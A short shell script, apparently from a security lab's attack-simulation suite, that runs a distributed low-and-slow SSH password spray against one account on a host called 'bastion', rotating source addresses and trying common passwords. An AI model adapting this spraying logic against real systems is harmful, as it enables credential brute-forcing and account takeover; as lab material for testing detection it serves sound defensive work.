#!/bin/sh
# A botnet: many addresses each try only a few passwords on ONE account (T1110, low-and-slow). R9.
STEP_TOTAL=1; . /lab/attacks/lib.sh
target=$(pick 1 deploy admin root)
n=$(by_level 6 10 16)
step "Spraying '$target' on bastion from $n different addresses"
i=0
while [ "$i" -lt "$n" ]; do
    use_ip
    t=$(rand 2 3); j=0
    while [ "$j" -lt "$t" ]; do
        pw=$(pick 1 123456 password Welcome1 Summer2026 Winter2026 Passw0rd! changeme letmein)
        ssh_try bastion "$target" "$pw"
        j=$((j + 1)); nap
    done
    drop_ips
    i=$((i + 1))
done
say "password spray finished against '$target'"
done_attack "spray finished"
